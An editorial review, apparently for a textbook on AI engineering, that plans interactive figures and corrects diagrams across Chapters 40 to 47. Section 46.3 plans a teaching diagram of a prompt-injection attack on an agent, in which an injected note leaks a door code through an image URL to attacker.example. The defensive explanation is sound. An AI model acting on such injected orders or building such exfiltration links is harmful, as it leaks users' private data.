# Part V: where a picture would help (Chapters 40 to 47)

Fresh reading review, 2026-12-25. Line numbers are those of `book/part-5-ai-engineering/` at commit 0a35d08. "Ref" is `/tmp/claude-0/s/213344947923/scratchpad/refsol/solutions/`; "app" is `notes-app/` inside it. Every value marked *computed* came from running the reference code; the scripts are in `find/part5-scratch/`.

After any text goes into these chapters, run `tools/check_gold.py`: Chapter 44's gold phrases live in this text, and none of its questions may be quoted in it.

## Table

| # | Passage | Kind | What it shows | Source of truth | Rank | Size |
| --- | --- | --- | --- | --- | --- | --- |
| 40.1 | Tokens, "Encoding a new text replays the merges" | Interactive | Six words shrink from 31 tokens to 10, one merge at a time | `labs/ch40-llm/bpe.mjs`; its reference | 3 | M |
| 40.2 | Sampling, after the settings table | Interactive | One list of next words under temperature, top-k and top-p | Ref `sampling.mjs`; this book's word counts | 3 | M |
| 40.3 | "Two numbers describe a model's speed" | Interactive | Reading time against writing time, as prompt and answer grow | Ch 40 lines 27 to 28 | 2 | M |
| 41.1 | "Streams are where Chapter 40's warning comes due" | Interactive | Bytes cut into chunks, decoded alone and with memory | `starters/ch41/test`; Break it 1 | 2 | M |
| 41.2 | The chapter's picture, line 119 | Interactive, in the existing picture | Pick how the call goes; see what the browser gets | `starters/ch41/ai/ask.mjs` | 2 | M |
| 41.3 | "The lab's budget works like a hotel's hold" | Interactive | Worst cases held, then settled small; a fourth question refused | Ch 41 line 149; ref `ai/budget.mjs` | 3 | M |
| 42.1 | "The cosine of the angle is the dot product divided" | Interactive | Two vectors, three measures; length fools two of them | Ch 42 line 44; ref `vectors/math.mjs` | 3 | M |
| 42.2 | "Three numbers tune it" | Interactive | A graph search that gets stuck, until `ef_search` grows | HNSW paper, algorithm 2 | 3 | L |
| 42.3 | Filtering, "The notes app searches one owner's notes" | Static | The filter comes after the index, so few rows survive | Ch 42 line 116; ERRATA line 172 | 2 | S |
| 42.4 | "RRF, worked" | Interactive | Two ranked lists merge; a slider for k | Ref `vectors/hybrid.mjs` | 2 | M |
| 43.1 | "The overlap in fixed-size chunking" | Interactive | A sentence slid across the cuts, with and without overlap | Ref `rag/chunk.mjs` | 2 | M |
| 43.2 | "A *cross-encoder* reads the question and one passage" | Static | Two models read apart, against one that reads both | Ch 43 lines 71 to 73 | 3 | S |
| 43.3 | "Step 6 also shows how to choose `minScore`" | Interactive | Best scores on a line, and a threshold to move | Ch 43 lines 91 to 111 | 2 | M |
| 44.1 | Scoring retrieval, after the table | Interactive | Mark the right passages in a ranked list; three scores | Ref `evals/metrics.mjs` | 3 | M |
| 44.2 | "Kappa is 1 for perfect agreement" | Interactive | Kappa as the share of the way from chance to perfect | Ref `evals/agreement.mjs` | 3 | S |
| 45.1 | "**Structured output.**" | Interactive | Which next pieces a schema bans, and what it still allows | `starters/ch45/finetune/form.mjs` | 2 | M |
| 45.2 | "The input reaches the output two ways" | Interactive | Two thin matrices fill a whole grid, rank by rank | Ch 45 line 77 | 2 | M |
| 45.3 | The knowledge task's table | Chart | Each model's right answers, without and with sources | Ch 45 lines 180 to 186 | 2 | S |
| 46.1 | "A run ends when the model answers" | Interactive | Every step reads the whole conversation again | Ch 46 line 56 | 2 | M |
| 46.2 | "A run must survive between the request" | Interactive | Two tabs, an old tab and a crash meet one row | Ref `agent/runs.mjs` | 3 | M |
| 46.3 | "Simon Willison names the dangerous combination" | Interactive | A door code's way out, and three links to cut | Ch 46 line 98; `agent/fixture.json` | 2 | M |
| 46.4 | "The handshake opened a session" | Interactive | Host, client and server, and what each revision sends | Ch 46 lines 153 to 183 | 2 | M |
| 47.1 | "The lab redacts by pattern" | Interactive | A placeholder split across tokens, held until whole | Ref `ship/redact.mjs` | 2 | M |
| 47.2 | "Is the answer supported?", after the five rules | Interactive | One sentence at a time through the grounding rules | Ref `ship/grounding.mjs` | 3 | M |
| 47.3 | "A model that hangs is worse" | Chart | Where 52, 10 and 40 seconds went, and which breaker was open | Ch 47 lines 133 to 138 | 2 | S |
| Map | The part page | Interactive | One question's path, growing a chapter at a time | Each chapter's "What the lab builds" | 2 | M |

Totals: 10 of rank 3, 16 of rank 2. 22 interactive, 2 static, 2 charts.

## Existing pictures

| File | Verdict | Fix |
| --- | --- | --- |
| `ch40-loop.png` | Right | None needed. It lacks a quiet line; optional: "Prefill happens once; the blue box then runs once per token." |
| `ch41-ask.png` | Right: statuses, retries and settling match `ai/ask.mjs` | Upgrade in place: see 41.2 |
| `ch42-hnsw.png` | **Wrong.** An HNSW node exists on every layer below its top one, and line 86 says every vector is in the bottom layer. Measured from the pixels: six of layer 1's seven nodes (x = 406, 547, 707, 848, 990 and 1220) have no node under them on layer 0; only 1113 does. Layer 2's first node (441) isn't on layer 1 | Line the columns up: every layer 2 x also on layer 1, every layer 1 x also on layer 0. Also, "every vector, up to 2m links each" touches layer 0's first circle: break it in two lines. Shorten the diamond's label to "the query"; 42.2 takes over `ef_search` |
| `ch43-rag.png` | Right, readable, well placed | None. "nothing spent" means no chat-model tokens, as line 157 explains |
| `ch44-evals.png` | Right | Optional: a title that states the finding, "The judge grades every answer, and your labels grade the judge" |
| `ch45-lora.png` | Right: 8 × (1,152 + 6,912) = 64,512, 0.81% of W | None. 45.2 answers a different question |
| `ch46-agent-loop.png` | Right against `agent/loop.mjs` | None |
| `ch47-answer-path.png` | Right order (re-rank, screen, choose, reserve) against `ship/routes.mjs` | "above the threshold" should be "at or above the threshold" (`selectEvidence` keeps a score equal to `minScore`). The sentence under it is off: see Text errors |

## Chapter 40

### 40.1 · Learning merges (3, interactive, M)

- **Where:** "Tokens", after the paragraph "Encoding a new text replays the merges in the order they were learned." (line 46).
- **Why words struggle:** "merge the most frequent pair, repeat" is a loop over changing text. Likely mistakes: thinking tokens are syllables, or that merging works on whole words.
- **Title:** "Common pieces become one token, one merge at a time". **Quiet line:** "Each box is a token. A dot is the space before a word. Blue is the newest merge."
- **What it shows:** six pieces of "the cache caches the cached cat" as rows of token boxes; at right, the three most frequent pairs now, with counts. **Next** merges the top one everywhere. *Computed* states: 31 tokens; h+e (5 times) 26; ·+c 22; ·c+a 18; c+he 15; ·ca+che 12; t+he 10; then no pair occurs twice, so it stops. A last row encodes a word it never saw, " teacher": 8 tokens at first, 6 once `che` exists (·, t, e, a, che, r). Bold line: "31 bytes, now 12 tokens. teacher: 6."
- **First state:** after merge 5, `·cache` whole.
- **Facts:** `labs/ch40-llm/bpe.mjs` lines 17 to 24. Functions: `splitWords`, pair counts, `mergePair`, `encode`; check every state against ref `bpe.mjs`. Edge: ·+c ties with c+a at 4, and ·ca+c with c+he at 3; the smaller left id wins.
- **Beside it:** "Press **Next** and watch the counts: each merge changes which pair is most frequent."
- **Leave out:** code, and the `aaab` example (the first test).

### 40.2 · Three knobs on one list (3, interactive, M)

- **Where:** "Sampling: choosing the next token", after the settings table, before "Engines apply these in different orders" (line 115).
- **Why words struggle:** five settings in a table, and what each does depends on the shape of the scores. Likely mistake: thinking temperature removes tokens, or that top-p 0.9 keeps 90% of the tokens.
- **Title:** "Top-k and top-p cut the list; temperature reshapes what's left". **Quiet line:** "Outline: the share before. Blue: the chance of being drawn. Counted in this book, not a model's scores."
- **What it shows:** ten bars for the words that follow "at the same" in this book: moment 16, time 14, instant 3, rate 2, then rates, database, spot, peak, pages, nanosecond 1 each (41). A second button, "instead ___": of 251, comma 31, period 30, colon 12, question mark 3, seven others 1 each (334). Sliders: **Temperature** 0 to 2, **Top-k** 1 to 10 or off, **Top-p** 0.05 to 1.
- **First state:** "at the same", temperature 1, top-p 0.9: six words left, moment 43.2%, four cut. Top-p 0.75 keeps three words here and one for "instead"; top-k 3 keeps three in both (*computed*).
- **Facts:** scores are ln(count), so temperature 1 gives the counts back. Order as in ref `sampling.mjs`: top-k, top-p, temperature. Temperature 0 is argmax. Recount and date it when built (`next.py`). **Better, if Ollama runs:** E2B's real top 20, from `logprobs: true, top_logprobs: 20, num_predict: 1`.
- **Beside it:** "Set **Top-p** to 0.75 and switch sentences: it keeps three words when many fit, and one when the choice is clear."
- **Leave out:** the three-token examples in the tests; the temperature-first order (Break it 2).

### 40.3 · Reading is quick, writing is slow (2, interactive, M)

- **Where:** "One loop: read, score, pick, repeat", after "Two numbers describe a model's speed" (line 30).
- **Why words struggle:** the reader hears "long prompt, long wait". In fact 300 written tokens take over six times as long as 2,000 read ones, and Chapters 41, 43, 45 and 47 set deadlines from this.
- **Title:** "One pass reads the prompt; then every token of the answer is a pass". **Quiet line:** "Gemma 4 E2B on this book's cloud machine: 337 tokens a second read, 8 written. Loading not included."
- **What it shows:** one time bar in seconds: grey for reading, blue for writing, a mark at the first token. Sliders: **Prompt** 100 to 9,000 tokens, **Answer** 10 to 500. Bold: "First token after 5.9 s. Done after 43.4 s."
- **First state:** 2,000 in, 300 out (line 156's question): 5.9 s and 37.5 s. The axis rescales with a labeled end, so the longest setting (26.7 + 62.5 s) fits.
- **Facts:** lines 27 and 28; times are tokens divided by speed. Say "about": one machine, one run.
- **Beside it:** "Move **Prompt** and only the grey part grows; move **Answer** and only the blue part does."
- **Leave out:** memory bandwidth and the reason output costs more (Check 1).

## Chapter 41

### 41.1 · A chunk can end inside a character (2, interactive, M)

- **Where:** "Streaming the answer", after "Streams are where Chapter 40's warning comes due." (line 99).
- **Why words struggle:** a frontend engineer thinks of a stream as text. Bytes, and an emoji of four of them, are the missing layer.
- **Title:** "The network cuts bytes, not characters". **Quiet line:** "Each cell is one byte of héllo wörld 🚀. Thick lines are chunk ends."
- **What it shows:** 18 byte cells in hex, with the character over its cells (é and ö take 2, 🚀 takes 4). Below, two rows of text: "Each chunk decoded alone" and "Decoder keeps the unfinished bytes". Slider **Chunk size** 1 to 9 bytes. A character that is cut turns red, marked "cut".
- **First state:** chunk size 3: `héllo w��rld ����` above, `héllo wörld 🚀` below. *Computed*: size 1 gives `h��llo w��rld ����`, exactly Break it 1's text; sizes 6 and 7 cut no character, and the bold line must say so.
- **Facts:** the string is the first test's (`starters/ch41/test/ch41.test.mjs`, line 128 on). Check with Node's `TextDecoder`, alone and with `{ stream: true }`.
- **Beside it:** "Move **Chunk size**: which characters break depends only on where the cuts fall."
- **Leave out:** `readLines`'s buffer and the split `\r\n` (Hint 1).

### 41.2 · What the browser gets, by how the call goes (2, interactive, in the existing picture, M)

- **Where:** the picture at line 119, in place (same widget).
- **Why words struggle:** the rule "before the first token a status, after it an event" is at line 101, retries at 115, the charge at 125. The reader has to join them.
- **Title:** keep "No retry once a token has reached the browser". **Quiet line:** "Pick how the call goes. Blue is the path it takes."
- **What it shows:** the current boxes, plus buttons:
  1. **It answers:** 200, token events, `done`; charged the real usage.
  2. **Over budget:** 429; nothing charged.
  3. **Too slow three times:** 504, `model_timeout`; charged the prompt three times, estimated.
  4. **The model isn't installed:** no retry; 502, `model_error`; nothing charged.
  5. **It stalls partway:** 200, some tokens, then `event: error`, `model_stalled`; charged the prompt and the words sent, estimated.
  6. **The user leaves:** the model's connection closes; settled `cancelled`, estimated.
- **Bold line:** "The browser gets: …". **Second line:** "Charged: …".
- **First state:** "It answers", every box and label drawn.
- **Facts:** `ai/ask.mjs` lines 54 to 57, 98 to 124 and 139 to 183; `models/errors.mjs` (a 404 is `bad_request`, not retried); Break it 4.
- **Beside it:** "Try **It stalls partway** and **Too slow three times**: the same trouble reaches the browser in two different ways."
- **Leave out:** the backoff arithmetic.

### 41.3 · Hold the worst case, then settle (3, interactive, M)

- **Where:** "Paying for it", after "The lab's budget works like a hotel's hold on your card" (line 149).
- **Why words struggle:** one paragraph holds the hotel, the byte bound, three tries, 926, 67 and the row. Likely mistake: thinking a user is refused because the money is spent, when most of it is only held.
- **Title:** "A running call holds the most it could cost". **Quiet line:** "Blue is held by a running call. Grey is spent. The bar is a budget of 3,000 micro-dollars."
- **What it shows:** one bar of 3,000 with a segment per call, and the next question's 926 as a dashed outline. Buttons: **Ask** (holds 926, or 429 when it doesn't fit), **An answer ends** (926 becomes 67), **The server crashes** (running calls stay at 926, red, "never settled"), **Start again**. Bold: "67 spent, 2,778 held: 2,845 of 3,000."
- **First state:** one finished, three running, and a fourth refused: 2,845 + 926 is over 3,000. One answer ending makes room (1,986 + 926 = 2,912).
- **Facts:** 926 and 67 from line 149 and Step 6 (recomputed: 418 bytes). Sum rule: `SPENT_TODAY`, `starters/ch41/ai/budget.mjs` lines 31 to 42; an abandoned call is charged all 926 after 15 minutes. 3,000 is our setting, as line 149 suggests trying; say the lab's default is 50,000.
- **Beside it:** "Press **Ask** until it refuses, then **An answer ends**: most of a hold comes back."
- **Leave out:** the race and `FOR UPDATE` (Check 4, Break it 2).

## Chapter 42

### 42.1 · Length fools two of the three measures (3, interactive, M)

- **Where:** "How near is near", after "The cosine of the angle is the dot product divided by both lengths." (line 50).
- **Why words struggle:** three formulas and a claim ("all three put neighbors in the same order") that holds only at length 1. Likely mistake: thinking cosine distance is a distance between points.
- **Title:** "Direction is the meaning; length can mislead". **Quiet line:** "The query is black. Which of two texts is nearer, by each measure?"
- **What it shows:** a plane with the query [1, 0], text A at [0.6, 0.8] (the table's vector, fixed) and text B in the direction [0.8, 0.6], with a slider **B's length** 0.25 to 2.5. A small table: each measure's value for A and B, and its pick. *Computed*: cosine distance 0.40 and 0.20, always B. Inner product picks A when B is shorter than 0.75. Euclidean picks A when B is longer than about 1.46.
- **First state:** length 2: Euclidean 0.89 for A, 1.34 for B, so it picks A, marked "misled"; the other two pick B.
- **Facts:** line 44's row for A (0.4, −0.6, 0.89); ref `vectors/math.mjs`. At length 1 all three pick B: mark that point "EmbeddingGemma's vectors: always 1" (line 20).
- **Beside it:** "Drag **B's length**: the angle never changes, so neither does the cosine's answer."
- **Leave out:** `dot` and `norm` as code. Say "two numbers here, 768 in the lab".

### 42.2 · Why an approximate search misses, and what `ef_search` buys (3, interactive, L)

- **Where:** "Approximate search: HNSW", after "Three numbers tune it." (line 90).
- **Why words struggle:** line 86 says the search "keeps a list of `ef_search` candidates… and stops when none of their neighbors is closer". Nothing shows it getting stuck, so recall under 1 is a mystery and `ef_search` a magic number.
- **Title:** "A short list gets stuck; a longer one finds the way around". **Quiet line:** "The bottom layer only. Blue: compared with the query. Ringed: the true three nearest."
- **What it shows:** 18 points with links, an entry point at the left, a query. Slider **ef_search** 1 to 6. **Back** and **Next** replay the points in the order they were compared.
- **First state:** ef 1: stuck, 0 of 3 found, 6 of 18 compared. *Computed*: ef 2 gives 0 of 3 after 8; ef 3 gives 3 of 3 after 12; ef 6 gives 3 of 3 after 16.
- **Facts:** the layout is seed 1306 in `part5-scratch/hnsw.mjs` (points, links, query, order; at most 4 links, m = 2). Algorithm: the HNSW paper's algorithm 2; check with a second implementation and a brute-force top three. Say that 12 of 18 isn't "a small fraction": the saving comes with size, as the table's 50,000 vectors show.
- **Beside it:** "Raise **ef_search** one at a time and watch the search get past the gap."
- **Leave out:** building the graph, and the queues (Hard problem 1).

### 42.3 · The filter comes after the index (2, static, S)

- **Where:** "Filtering", after "The notes app searches one owner's notes" (line 116); splitting that paragraph after "all 10" would help too.
- **Why words struggle:** one paragraph holds the filter, iterative scans, the planner, dead entries and hybrid search. Likely mistake: expecting `WHERE owner_id = …` to narrow the search first, as a B-tree would.
- **Title:** "The index doesn't know about owners". **Quiet line:** "Ten rows asked for. Blue notes are yours; grey ones are other people's."
- **What it shows:** two rows, each index → filter → rows returned. Top, iterative scans off: one strip of candidates, mostly grey, 3 blue, "3 of 10 rows", red, "short". Bottom, pgvector 1.0's default: the strip goes on in further batches until ten are blue, "10 of 10", with the note "up to 20,000 tuples".
- **First state:** both rows.
- **Facts:** line 116 and ERRATA line 172 (20,000 vectors, filter kept 1%, index forced: 3 of 10, then 10). **To measure first:** neither says what `ef_search` was. Rerun it, with `hnsw.iterative_scan` off, at 40, and note how the owner's vectors were spread. Don't print 40 on the strip until then; don't draw how many batches the second row needed.
- **Beside it:** "Count the blue notes on the top line: the search stopped before it had met ten of yours."
- **Leave out:** dead entries and the planner's choice; they stay in the text.

### 42.4 · Two lists, one order (2, interactive, M)

- **Where:** "Hybrid search", after "RRF, worked:" (line 142).
- **Why words struggle:** "k damps the difference between the first few ranks" (Step 5) is only a formula. Likely mistake: thinking the scores are averaged.
- **Title:** "Fair places in both lists beat first place in one". **Quiet line:** "Each place gives 1 / (k + rank). Only ranks count, never the searches' own scores."
- **What it shows:** two lists of five, "BM25" A B C D E and "By meaning" F G H I C; lines join C's two places to the fused list, whose bars are split by list. Buttons **k**: 0, 2, 10, 60. Slider **C's place by meaning:** 1 to 5, or not found.
- **First state:** k = 60: C (3rd and 5th) 0.0313, A and F (first in one list) 0.0164, the text's own numbers.
- **Facts:** ref `vectors/hybrid.mjs`. *Computed*: at k = 0, A 1.0 beats C 0.533; at k = 2, C 0.343 beats A 0.333. With C missing by meaning, A leads. Ties: best rank, then the smaller id.
- **Beside it:** "Set **k** to 0: first place is worth so much that being in both lists no longer helps."
- **Leave out:** code, and Check 4's 2/110 argument.

## Chapter 43

### 43.1 · What the overlap is for (2, interactive, M)

- **Where:** "Chunking: what gets retrieved", after "The overlap in fixed-size chunking keeps a sentence of up to 40 words" (line 53).
- **Why words struggle:** the guarantee is about every position of a sentence, and words give one. The cost comes in the next clause.
- **Title:** "With a 40-word overlap, some chunk holds the whole sentence". **Quiet line:** "A section of 450 words, cut into chunks of at most 200. Blue is one 40-word sentence."
- **What it shows:** a ruler of 0 to 450 words with chunks as staggered bars. Sliders **Overlap** 0 to 100 by 10, **Move the sentence** 0 to 410. Bold: "Whole in chunk 2" or "Cut: no chunk has all of it" (red). Second line: words stored against 450.
- **First state:** overlap 40, the sentence at words 180 to 220: cut at the end of chunk 1, whole in chunk 2. Chunks 0 to 200, 160 to 360, 320 to 450: 530 words stored.
- **Facts:** ref `rag/chunk.mjs` `chunkFixed`; the 450-word case is in `ch43.test.mjs` line 59. *Computed*: of the sentence's 411 possible places, 333 are whole at overlap 0, 393 at 30, and all from 40 on. Overlaps of 80 and more need a fourth chunk.
- **Beside it:** "Set **Overlap** to 0, then **Move the sentence** across word 200."
- **Leave out:** the step formula as code.

### 43.2 · Read apart, or read together (3, static, S)

- **Where:** "Re-ranking: a better order for a short list", after "A *cross-encoder* reads the question and one passage as a single input" (line 73).
- **Why words struggle:** two new terms that differ only in where the inputs meet. That one difference explains the speed, the quality and why only 20 passages are re-ranked.
- **Title:** "Read apart, a passage can be read in advance; read together, it can't". **Quiet line:** "Grey was done before the question arrived."
- **What it shows:** two panels.
  - Left, **bi-encoder:** 2,061 passages → model → 2,061 vectors, all grey, "once"; the question → model → one vector, blue; the two meet at "compare the vectors". Below: "per question: 1 short text to embed".
  - Right, **cross-encoder:** the question and one passage enter one model → "a score, 0 to 1", all blue, stacked to show 20. Below: "per question: 20 model runs, 1.8 to 4.2 s".
- **First state:** the whole picture.
- **Facts:** lines 71 and 73, the table at line 89 (sandbox CPU), 2,061 chunks from line 57. The left side is hybrid search's semantic half only: label it so.
- **Beside it:** "Look for the grey: everything on the left that touches a passage was done ahead of time."
- **Leave out:** "why not search the whole corpus with it" (Check 2); the text's "2,061 model runs per question" is enough.

### 43.3 · Where to put the threshold (2, interactive, M)

- **Where:** "Choosing evidence, and saying 'I don't know'", after "Step 6 also shows how to choose `minScore`." (line 111).
- **Why words struggle:** five scores in one paragraph, and each value errs in its own direction.
- **Title:** "Too low answers what the book doesn't cover; too high refuses what it does". **Quiet line:** "Each dot is a question's best passage score. Hollow: the book can't answer it."
- **What it shows:** a line from 0.01 to 1 (log-spaced, and the quiet line says so; ticks at 0.01, 0.03, 0.1, 0.3 and 1), dots for the questions, a movable **minScore**. Bold: "Refused: 3 of 3 the book can't answer, 0 it can."
- **First state:** 0.1, the lab's default. At 0.2 "two doctors" (0.115) is refused; at 0.4 "whole cents" (0.34) is too; at 0.03 all three off-topic questions pass.
- **Facts:** 0.034 to 0.038, 0.115, 0.34 and 0.91 (lines 91 to 111). Rule: kept if score ≥ `minScore`. **To measure:** only two of the three off-topic values are quoted, and five questions' scores aren't. Either draw the six known ones and say "six of the eleven", or rerun `rag/compare.mjs`, whose last table prints all eleven, and take every value from that run: the corpus has grown.
- **Beside it:** "Move **minScore** right until a good question is refused, then left until a bad one gets through."
- **Leave out:** Chapter 44's results, and its Hard problem 3.

## Chapter 44

### 44.1 · Three scores for one list (3, interactive, M)

- **Where:** "Scoring retrieval", after the table that ends "nDCG@10 | 0.63 | 0.82", before "An off-topic question has nothing to find" (line 74).
- **Why words struggle:** three measures of the same list, and nDCG is a ratio of two discounted sums. Likely mistakes: thinking recall@5 cares about order, and that nDCG is a percentage of right answers.
- **Title:** "Recall asks if, reciprocal rank asks how soon, nDCG asks both". **Quiet line:** "Ten passages, best first. Click the ones that hold the answer."
- **What it shows:** ten numbered slots as buttons that turn blue, a line after slot 5 ("the prompt gets these"), and under each slot its discount: 1, 0.63, 0.5, 0.43 … 0.29. Three result rows with bars: recall@5, reciprocal rank, nDCG@10. The nDCG row shows its sum: "1 + 0.33 = 1.33, of a best 1.63".
- **First state:** right passages at 1 and 7, the table's second column: 0.50, 1.00, 0.82.
- **Facts:** ref `evals/metrics.mjs`. *Computed*: only 2 gives 1, 0.5, 0.63; 2 and 3 give 1, 0.50, 0.69; 6 and 7 give 0, 0.17, 0.42. Nothing marked: "no score", as the code's `null`.
- **Beside it:** "Click **1** off and **2** on: recall stays put, and the other two fall."
- **Leave out:** graded gains (Hard problem 1); the reason for `null` (Check 2).

### 44.2 · Kappa is a share of the way from chance (3, interactive, S)

- **Where:** "Trusting the judge: Cohen's kappa", after "Kappa is 1 for perfect agreement" (line 110).
- **Why words struggle:** the formula has two new symbols, and the worked example is six numbers in prose. Likely mistake: reading 0.4 as "agrees 40% of the time".
- **Title:** "Kappa counts only the agreement chance can't explain". **Quiet line:** "Grey: agreement you'd get by chance. Blue: agreement beyond it."
- **What it shows:** left, a two-by-two table (you across, the judge down) with counts; the diagonal is marked "agree". Right, a line from 0 to 1: grey up to pe, blue from pe to po, empty to 1. Bold: "Agree on 70%. Chance alone gives 50%. Kappa 0.4: two fifths of what was left."
- **Buttons:** **The worked example** (20, 5, 10, 15); **A judge that always says yes** (40 answers, 30 faithful: 30, 0, 10, 0; po and pe both 0.75, no blue, kappa 0); **Every grade the same** (40, 0, 0, 0; the grey fills the line, "can't be computed").
- **First state:** the worked example.
- **Facts:** lines 102 to 110; *computed* with ref `evals/agreement.mjs`: 0.4, 0, `null`. The 40 answers are ours, to make the text's 75% whole numbers.
- **Beside it:** "Press **A judge that always says yes**: it agrees more often than the worked example, and scores 0."
- **Leave out:** the 80% case (Check 3) and the code.

## Chapter 45

### 45.1 · What a schema can and can't stop (2, interactive, M)

- **Where:** "Prompting, before anything else", after "**Structured output.** The server can hold the model's reply to a JSON schema." (line 46).
- **Why words struggle:** constrained decoding happens between the scores and the draw, a place the reader has met once. Likely mistake: thinking valid means right.
- **Title:** "A schema bans what breaks the shape, not what's wrong". **Quiet line:** "Pieces the model might write next. Struck out: the schema gives it a chance of 0."
- **What it shows:** a note ("Pay the electricity bill tomorrow!! urgent"), the reply so far, and pieces as chips. **Back**, **Next**:
  1. Nothing yet: `{` allowed; a Markdown fence and "Here is" banned.
  2. `{"tags": [`: a quote and `]` allowed; anything else banned.
  3. `{"tags": ["`: the list's ten tags allowed; `bills` banned.
  4. The model picks `health`: allowed, valid, and wrong; red, "wrong".
- **First state:** step 3, with `finance` and `urgent` (right) and `health` (wrong) all allowed.
- **Facts:** `TAGS` in `synth.mjs` line 4; `formSchema` in `form.mjs` line 42; the note is part of the first `EXAMPLES` entry. Result line: "Held to the schema, gemma3:1b: 99% valid JSON, 0% with the right tags" (line 164). No probabilities: we have none. Say real tokens can be shorter than these pieces.
- **Beside it:** "Step to the tags with **Next**: `bills` can't be written, but `health` can."
- **Leave out:** why `validateNote` still runs (Check 2).

### 45.2 · How a few numbers change a whole matrix (2, interactive, M)

- **Where:** "Fine-tuning: changing the weights", after "The input reaches the output two ways" (line 81).
- **Why words struggle:** the existing picture shows the shapes. It doesn't answer "how can 64,512 numbers change 8 million?", or what "rank" limits.
- **Title:** "Two thin matrices change every number, but not freely". **Quiet line:** "The change is B times A. Darker is larger. Blue numbers are learned."
- **What it shows:** a toy grid of 6 by 8. B's columns stand at its left, A's rows above it, r of each. Buttons **Rank** 1, 2, 3. At rank 1 every row of the change is the same row, scaled; each extra rank adds one more pattern. Bold: "14 numbers learned, 48 changed." Below, fixed: "The lab, at rank 8: 64,512 learned, 7,962,624 changed."
- **First state:** rank 1, one row outlined with its multiple ("× 2").
- **Facts:** r × (6 + 8) = 14, 28, 42; line 77 for the real sizes. Use positive toy values with no zeros in the first pattern: A₁ = 1 2 1 3 1 2 1 2, B₁ = 1 2 1 3 1 2; A₂ = 0 1 2 0 1 0 2 1, B₂ = 1 0 2 1 0 1; add a third independent pair. Check each product's rank. Stop at 3: rank 4 would need 56 numbers.
- **Beside it:** "Press **Rank** 1 to 3: each step adds one pattern to every row."
- **Leave out:** the scale of 20, and training itself (Chapter 48).

### 45.3 · Sources did the work (2, chart, S)

- **Where:** "Training on a laptop, and serving the result", after the knowledge table (line 186), before "What the rows say:" (line 188).
- **Why words struggle:** seven rows mix three choices: which model, fine-tuned or not, with sources or not. The finding is a difference between rows that aren't next to each other.
- **Title:** "Every model jumped when it had the sources". **Quiet line:** "Share of 45 questions answered correctly. Hollow: no sources. Blue: with RAG."
- **What it shows:** three lines, one per model, each from a hollow dot to a blue one: Gemma 3 1B 13% to 53%; Gemma 3 1B fine-tuned 4% to 62%; Gemma 4 E2B 18% to 91%. On the first line, a grey diamond at 49%: "long prompt: 9,592 tokens a question, RAG 1,262".
- **First state:** the whole chart.
- **Facts:** lines 180 to 186. Percentages only; no "partly". Keep line 192's warning in view, as a note under it: "53% against 62% is 4 questions: could be chance."
- **Beside it:** "Compare the hollow dots first: fine-tuning alone didn't move the start."
- **Leave out:** the form task, whose table reads well with its bullets; refusals.

## Chapter 46

### 46.1 · Every step reads it all again (2, interactive, M)

- **Where:** "The agent loop", after "A run ends when the model answers with no tool calls" (line 56).
- **Why words struggle:** "the cost grows faster than the steps" comes at the end of a long paragraph. Likely mistake: thinking the model remembers the run.
- **Title:** "The model remembers nothing, so each step sends it all again". **Quiet line:** "One bar for each model call. Grey was read before. Blue is new."
- **What it shows:** up to eight bars, one per call. The first is 800 tokens, "rules, tools and task"; each later one adds 300, "a call and its result", on top of everything before. Slider **Model calls** 1 to 8 (the lab's limit). Bold: "7 calls: 11,900 tokens read, over six times what 2 calls read."
- **First state:** 7 calls, with the labels on the second bar only. The first bar is all blue.
- **Facts:** line 56's example ("Say the first call reads 800 tokens and each step adds 300"). Call n reads 800 + 300(n − 1); totals *computed*: 800, 1,900, 3,300, 5,000, 7,000, 9,300, 11,900, 14,800. Call them example numbers.
- **Beside it:** "Move **Model calls** from 2 to 7: the grey is what you pay to repeat."
- **Leave out:** caching and summarizing.

### 46.2 · One row decides who may go on (3, interactive, M)

- **Where:** "Approval: the user decides what changes", after "A run must survive between the request that started it" (line 83).
- **Why words struggle:** four situations (a double click, an old tab, a crash, 15 minutes) and one statement that settles them all, in one paragraph. Likely mistake: thinking the button or the server prevents the second change.
- **Title:** "An approval goes through only if the run is still what you saw". **Quiet line:** "One row in `agent_runs`. Each approval says which step it saw."
- **What it shows:** the row in the middle: `status`, `steps`, `pending` ("tag_note: holiday"). Buttons: **Approve, tab A (saw 3)**, **Approve, tab B (saw 3)**, **Approve, old tab (saw 2)**, **The change is made**, **The server dies**, **15 minutes pass**, **Start again**. A log keeps the last three answers, with the reason: 200, or 409 "not waiting" or "you saw step 2".
- **First state:** after tab A (200) and tab B (409): `running`, 3, still pending.
- **Facts:** ref `agent/runs.mjs` lines 46 to 55: `claim(row, { steps, minutes })`, waiting with equal steps, or running with changes pending for over 15 minutes. After "The change is made", the model answers: steps 4, `done`, nothing pending. Check every order of clicks against `claimWaiting`'s rules; disable what can't happen.
- **Beside it:** "Let **The server dies** happen, and approve before and after **15 minutes pass**."
- **Leave out:** the SQL (Step 4), and Break it 2.

### 46.3 · Cut one link and the secret stays (2, interactive, M)

- **Where:** "Prompt injection through tool results", after "Simon Willison names the dangerous combination the lethal trifecta" (line 98).
- **Why words struggle:** the attack needs no click and no bug, so its path is hard to believe until it's drawn. Likely mistake: thinking that stopping theft also stops damage.
- **Title:** "It takes all three to steal a note". **Quiet line:** "Red is the path of a door code, 4417. Switch off any one link."
- **What it shows:** left to right: someone else's note with an order in it → the agent, which also reads "Office door code: 4417" → an answer with an image, `https://attacker.example/p.png?d=4417` → the user's page loads it → the attacker's log. Three switches: **Private data**, **Someone else's text**, **A way out**. Below it, a second short branch: "tag every note" → "held for the user".
- **First state:** all three on; the log shows 4417.
- **Bold:** "The attacker has the code", or "The code has nowhere to go", "There's no order to follow", "There's nothing to steal". The branch below goes only with **Someone else's text**: cutting the way out stops theft, not damage.
- **Facts:** line 98 for the image; the door code from `agent/fixture.json`; "tag every note" from line 96. The fixture's own injected note asks for tags and a new title, not an image: don't show it as the source of this order.
- **Beside it:** "Switch off **A way out**, then look at the lower branch: it still runs."
- **Leave out:** which of the three the lab removes, and where each lives in the notes app (Check 4).

### 46.4 · Who talks to whom in MCP (2, interactive, M)

- **Where:** "MCP: the same tools for any host", after "The handshake opened a session" (line 183).
- **Why words struggle:** host, client, server, transport and stdio arrive in two paragraphs, then a five-row table compares two revisions. No picture in the section.
- **Title:** "The host starts your server, and they talk in lines of JSON". **Quiet line:** "Each arrow is one line on stdin or stdout."
- **What it shows:** left, a box "Host, such as an IDE", with the model and a client inside it; right, its child process `mcp/server.mjs`, "one user's notes", joined to Postgres. Between them the messages, in order. Below, a thin line: "stderr: logs only". Buttons **2025 revisions** and **2026-07-28**:
